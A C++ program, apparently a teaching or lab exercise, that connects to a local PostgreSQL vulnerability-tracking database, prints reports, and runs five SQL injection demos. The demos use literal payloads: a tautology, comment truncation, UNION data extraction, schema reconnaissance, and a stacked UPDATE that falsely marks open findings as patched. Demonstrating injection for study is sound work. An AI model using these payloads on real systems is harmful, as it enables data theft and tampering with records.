#include "injections.h"
#include "queries.h"

#include <iostream>
#include <string>
#include <pqxx/pqxx>

int main() {
    const std::string connStr =
        "host=127.0.0.1 port=5432 dbname=vuln_assets_db user=postgres password=your_passwd";

    try {
        pqxx::connection conn(connStr);
        if (!conn.is_open()) {
            std::cerr << "Не удалось подключиться к БД.\n";
            return 1;
        }

        printOpenCriticalFindings(conn);
        findAssetsBySeverity(conn, "critical");
        printDepartmentStats(conn);
        printHighRiskDepartments(conn);
        printServerSoftwareMap(conn);

        demoInjection1Tautology(conn, "low' OR '1'='1");
        demoInjection2Comment(conn, "srv-db-01'--");
        demoInjection3UnionDepartments(conn, "' UNION SELECT code, name FROM departments --");
        demoInjection4SchemaRecon(
            conn,
            "' UNION SELECT table_name, table_type FROM information_schema.tables "
            "WHERE table_schema = 'public' --"
        );
        demoInjection5StackedUpdate(
            conn,
            "srv-web-01'; UPDATE findings SET status = 'patched' WHERE status = 'open'; --"
        );
    } catch (const std::exception& e) {
        std::cerr << "Ошибка PostgreSQL: " << e.what() << "\n";
        return 1;
    }

    return 0;
}
